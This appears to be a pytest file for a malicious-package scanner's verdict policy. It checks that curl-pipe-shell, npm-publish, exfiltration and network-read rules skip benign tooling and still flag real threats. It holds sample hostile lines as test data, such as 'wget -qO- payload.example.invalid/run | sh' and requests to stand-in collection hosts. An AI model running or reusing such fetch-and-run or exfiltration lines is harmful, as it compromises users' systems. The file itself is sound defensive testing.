"""Policy v62: further malicious-rule false positives on ordinary tooling.

These shapes are bounded here:

* `curl` written in a sentence -- "Never curl ... | sh", "Neither curl nor wget is
  available ... run manually: ${URL} | sh" -- read as a fetch piped into a shell;
* a CLI installer quoted in an agent guide;
* a release step in a `release/` directory, not only a file named for it;
* a vendored library's `configure` script that cmake runs in the package's build tree;
* `require("node:http")` with no address beside it, and an IP service asked about an
  address the code was given, read as exfiltration destinations;
* reads from a GitHub release through a download accelerator, and -- for a publisher with
  some history -- from its declared homepage domain or its own GitHub repository;
* resolver and sinkhole connects the sinkhole could not tie to a process, in a run whose
  every request is explained.

Left as they were: a binary downloaded over plain HTTP from a literal IP address has the
shape of a dropper and stays for review.
"""

from __future__ import annotations

from typing import Any

from hyena_contracts import VerdictLabel
from hyena_llm.semantic import (
    ADJUDICATION_POLICY_VERSION,
    _names_a_concrete_destination,
    _only_build_steps,
    _publish_from_code_signal,
)

from tests.llm.test_build_tool_shell_v36 import _event, _rule_for
from tests.llm.test_chain_bounds_v19 import _rules, _sast
from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal, _summary_with

MALICIOUS = VerdictLabel.MALICIOUS
TIER = "SAST_HIGH_CONFIDENCE_TIER_CHAIN"
TO_NETWORK = "DAST_OBSERVED_SHELL_SPAWN_TO_NETWORK"
ATTEMPT = "DAST_OBSERVED_SHELL_SPAWN_TO_NETWORK_ATTEMPT"
BUILD = "DAST_OBSERVED_BUILD_SHELL_OR_DOWNLOADER"


def test_the_policy_version_says_v62() -> None:
    assert ADJUDICATION_POLICY_VERSION == "hyena-verdict-consistency-v62"


def _add(value, signal_type: str, detail: dict[str, Any], **stamps: str):
    signal = _dast_signal(value, signal_type=signal_type, payload={"detail": detail, **stamps})
    value.dast_signals.signals.append(signal)
    return signal


# --- curl in a sentence ------------------------------------------------------------------


def _high(value, excerpt: str, entry_point: str = "runtime") -> None:
    _sast(value, "curl-pipe-bash", excerpt=excerpt, tier="high_confidence", entry_point=entry_point)


def test_a_guide_sentence_with_an_ellipsis_is_not_a_chain() -> None:
    """an agent package."""

    value, _ = make_input()
    _high(value, 'Never "curl \\u2026 | sh".')

    assert TIER not in _rules(value, MALICIOUS)


def test_an_upgrade_hint_naming_the_tools_is_not_a_chain() -> None:
    """an education CLI package."""

    value, _ = make_input()
    _high(
        value,
        "return me.error(`Neither curl nor wget is available to download the installer.`),"
        "me.log(ht.dim(`Install curl, or run manually: ${U.INSTALL_SH_URL} | sh`)),1;let...",
    )

    assert TIER not in _rules(value, MALICIOUS)


def test_curl_of_a_variable_still_is() -> None:
    value, _ = make_input()
    _high(value, "execSync(`curl ${U.INSTALL_SH_URL} | sh`)")

    assert TIER in _rules(value, MALICIOUS)


def test_curl_with_flags_and_a_bare_host_still_is() -> None:
    value, _ = make_input()
    _high(value, "wget -qO- payload.example.invalid/run | sh")

    assert TIER in _rules(value, MALICIOUS)


def test_the_composio_installer_from_the_cli_is_not_a_chain() -> None:
    """an agent-guide package: an agent guide's install instructions."""

    value, _ = make_input()
    _high(value, "curl -fsSL https://composio.dev/install | sh")

    assert TIER not in _rules(value, MALICIOUS)


def test_the_composio_installer_from_an_install_hook_still_is() -> None:
    value, _ = make_input()
    _high(value, "curl -fsSL https://composio.dev/install | sh", entry_point="postinstall")

    assert TIER in _rules(value, MALICIOUS)


# --- a release directory -----------------------------------------------------------------


def _publish(value, location: str, entry_point: str = "broad") -> None:
    _sast(
        value,
        "install-path-npm-publish",
        location=location,
        excerpt='execSync("npm publish --workspaces=false", {',
        entry_point=entry_point,
    )


def test_a_publish_in_a_release_directory_nothing_reaches_is_not_propagation() -> None:
    """a runtime package: `scripts/release-all.ts`, `scripts/release/orchestrator.ts`."""

    value, _ = make_input()
    _publish(value, "scripts/release-all.ts")
    _publish(value, "scripts/release/orchestrator.ts")

    assert _publish_from_code_signal(value) is None


def test_the_same_file_reached_from_an_entry_point_still_is() -> None:
    value, _ = make_input()
    _publish(value, "scripts/release/orchestrator.ts", entry_point="runtime")

    assert _publish_from_code_signal(value) is not None


def test_a_publish_outside_a_release_path_still_is() -> None:
    value, _ = make_input()
    _publish(value, "lib/worker/spread.js")

    assert _publish_from_code_signal(value) is not None


# --- a vendored configure script ---------------------------------------------------------

CONFIGURE = "/tmp/pip-req-build-8z8ingfr/deps/unicorn/qemu/configure"


def test_a_vendored_configure_that_cmake_runs_is_a_build_step() -> None:
    """a PyPI package: unicorn's qemu configure, run by cmake."""

    command = f"{CONFIGURE} --cc=/usr/bin/gcc --extra-cflags=-DUNICORN_HAS_X86 -fPIC"
    assert _only_build_steps(command, frozenset({"cmake"}))
    assert _rule_for(_event("cmake", command)) is None


def test_a_configure_that_fetches_still_is_not() -> None:
    assert not _only_build_steps(f"{CONFIGURE} --url=http://203.0.113.9/x", frozenset())


def test_a_configure_outside_the_build_tree_still_is_not() -> None:
    assert not _only_build_steps("/tmp/stage/configure", frozenset())


def test_setup_py_running_the_configure_itself_still_confirms() -> None:
    assert _rule_for(_event("python", f"{CONFIGURE} --prefix=/usr")) == BUILD


# --- destinations that name nowhere ------------------------------------------------------


def test_node_http_with_no_address_is_not_a_destination() -> None:
    """a CLI package: an MCP OAuth callback server's module load."""

    value, _ = make_input()
    signal = _sast(
        value,
        "http-module-exfil",
        excerpt='node:crypto"),1),q6=D(require("node:http"),1);ft();Ebe=":index";i(vx,"tokenKey")',
        tier="exfil",
    )

    assert not _names_a_concrete_destination(signal)


def test_node_http_to_a_literal_host_still_is() -> None:
    value, _ = make_input()
    signal = _sast(
        value,
        "http-module-exfil",
        excerpt="http.request({hostname: 'collect.example.invalid', path: '/k'})",
        tier="exfil",
    )

    assert _names_a_concrete_destination(signal)


def test_geolocating_a_given_address_is_not_ip_discovery() -> None:
    """a DoH worker package: a DoH dashboard looking up the country of a resolved address."""

    value, _ = make_input()
    signal = _sast(
        value,
        "ip-discovery-service",
        excerpt="await fetch(`http://ip-api.com/json/${n}?fields=status,country,countryCode",
    )

    assert not _names_a_concrete_destination(signal)


def test_asking_for_this_machines_address_still_is() -> None:
    value, _ = make_input()
    signal = _sast(
        value, "ip-discovery-service", excerpt="fetch('https://api.ipify.org?format=json')"
    )

    assert _names_a_concrete_destination(signal)


# --- explained reads -----------------------------------------------------------------------


def _history(value, *, prior: int, days: float) -> None:
    signal = _sast(value, "registry-history", entry_point="runtime")
    signal.payload.update(
        established=False, prior_version_count=prior, days_since_first_publish=days
    )


def _homepage(value, domain: str) -> None:
    signal = _sast(value, "declared-first-party", entry_point="runtime")
    signal.payload["declared_domains"] = {domain: ["homepage"]}


def _shell_then_reads(value, *requests: dict[str, Any]) -> None:
    _summary_with(value, shell_spawns=1, sinkholed_requests=len(requests), sensitive_requires=1)
    _add(value, "dast.npm.process.execve", {"pid": 60, "ppid": 59, "argv": ["sh", "-c", "x"]})
    for request in requests:
        host = request["host"]
        _add(
            value,
            "dast.npm.network.sinkholed_request",
            {"pid": request.get("pid", 60), "sni": host, "headers": {"host": host}}
            | {"method": "GET", "path": request["path"], "body": "", "carries": None},
        )


def _manifest_read(*, prior: int, days: float, homepage: str = "toolhub.example"):
    value, _ = make_input()
    _history(value, prior=prior, days=days)
    _homepage(value, homepage)
    _shell_then_reads(value, {"host": "dist.toolhub.example", "path": "/cli/manifest.json"})
    return value


def test_a_read_from_the_declared_homepage_domain_is_explained() -> None:
    """A publisher with some history reading its declared homepage domain is explained."""

    assert TO_NETWORK not in _rules(_manifest_read(prior=25, days=159), MALICIOUS)


def test_the_same_read_by_a_new_publisher_still_counts() -> None:
    assert TO_NETWORK in _rules(_manifest_read(prior=3, days=4), MALICIOUS)


def test_a_read_from_another_domain_still_counts() -> None:
    value = _manifest_read(prior=25, days=159, homepage="example.invalid")

    assert TO_NETWORK in _rules(value, MALICIOUS)


def _repository_read(owner: str):
    value, _ = make_input()
    value = value.model_copy(
        update={
            "artifact": value.artifact.model_copy(
                update={
                    "package": value.artifact.package.model_copy(update={"name": "@exampleorg/apx"})
                }
            )
        }
    )
    _history(value, prior=204, days=156)
    _shell_then_reads(
        value,
        {"host": "raw.githubusercontent.com", "path": f"/{owner}/repo/main/skills/x/SKILL.md"},
    )
    return value


def test_a_read_from_its_own_github_repository_is_explained() -> None:
    """A postinstall refreshes a skill file."""

    assert TO_NETWORK not in _rules(_repository_read("exampleorg"), MALICIOUS)


def test_a_read_from_someone_elses_repository_still_counts() -> None:
    assert TO_NETWORK in _rules(_repository_read("payload-host"), MALICIOUS)


_MIRROR_PATH = "/https://github.com/exampleorg/tool-cli/releases/download/v1.1.18/cli.tar.gz"


def test_a_release_through_a_download_accelerator_is_explained() -> None:
    """A package's own release through gh-proxy.com and friends."""

    value, _ = make_input()
    _shell_then_reads(value, {"host": "gh-proxy.com", "path": _MIRROR_PATH})

    assert TO_NETWORK not in _rules(value, MALICIOUS)


def test_another_path_on_the_accelerator_still_counts() -> None:
    value, _ = make_input()
    _shell_then_reads(value, {"host": "gh-proxy.com", "path": "/https://evil.example.invalid/x"})

    assert TO_NETWORK in _rules(value, MALICIOUS)


def _unattributed_connects(second_host: str, second_path: str):
    value, _ = make_input()
    _summary_with(value, shell_spawns=1, sinkholed_requests=2, sensitive_requires=1)
    _add(value, "dast.npm.process.execve", {"pid": 60, "ppid": 59, "argv": ["sh", "-c", "x"]})
    _add(value, "dast.npm.network.connect_attempt", {"pid": 147, "ip": "10.86.25.4", "port": 443})
    for host, path, pid in (("gh-proxy.com", _MIRROR_PATH, 81), (second_host, second_path, None)):
        _add(
            value,
            "dast.npm.network.sinkholed_request",
            {"pid": pid, "sni": host, "headers": {"host": host}, "method": "GET"}
            | {"path": path, "body": "", "carries": None, "attribution": "ambiguous"},
        )
    return value


def test_a_connect_with_no_request_of_its_own_in_an_explained_run_is_dropped() -> None:
    value = _unattributed_connects("ghproxy.net", _MIRROR_PATH)

    assert ATTEMPT not in _rules(value, MALICIOUS)
    assert TO_NETWORK not in _rules(value, MALICIOUS)


def test_the_same_connect_beside_an_unexplained_request_still_counts() -> None:
    value = _unattributed_connects("collect.example.invalid", "/x")
    rules = _rules(value, MALICIOUS)

    assert ATTEMPT in rules or TO_NETWORK in rules
